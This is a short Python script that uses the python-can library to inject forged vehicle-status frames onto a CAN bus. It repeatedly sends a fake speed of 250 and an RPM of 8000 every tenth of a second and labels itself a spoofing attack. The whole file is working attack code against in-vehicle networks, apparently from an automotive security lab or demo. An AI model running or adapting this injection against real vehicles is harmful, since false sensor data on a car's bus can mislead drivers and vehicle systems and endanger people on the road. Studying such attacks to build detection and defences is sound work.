import can
import time

from config import CHANNEL, INTERFACE, VEHICLE_STATUS_ID

bus = can.interface.Bus(channel=CHANNEL, interface=INTERFACE)

print("Injecting fake speed and RPM...")

try:
    while True:

        fake_speed = 250
        fake_rpm = 8000

        msg = can.Message(
            arbitration_id=VEHICLE_STATUS_ID,
            data=[
                fake_speed,
                fake_rpm & 0xFF,
                (fake_rpm >> 8) & 0xFF,
                0, 0, 0, 0, 0
            ],
            is_extended_id=False
        )

        bus.send(msg)

        print(
            f"Spoofed Speed={fake_speed} "
            f"RPM={fake_rpm}"
        )

        time.sleep(0.1)
except KeyboardInterrupt:
    print("\nSpoofing attack stopped.")
finally:
    bus.shutdown()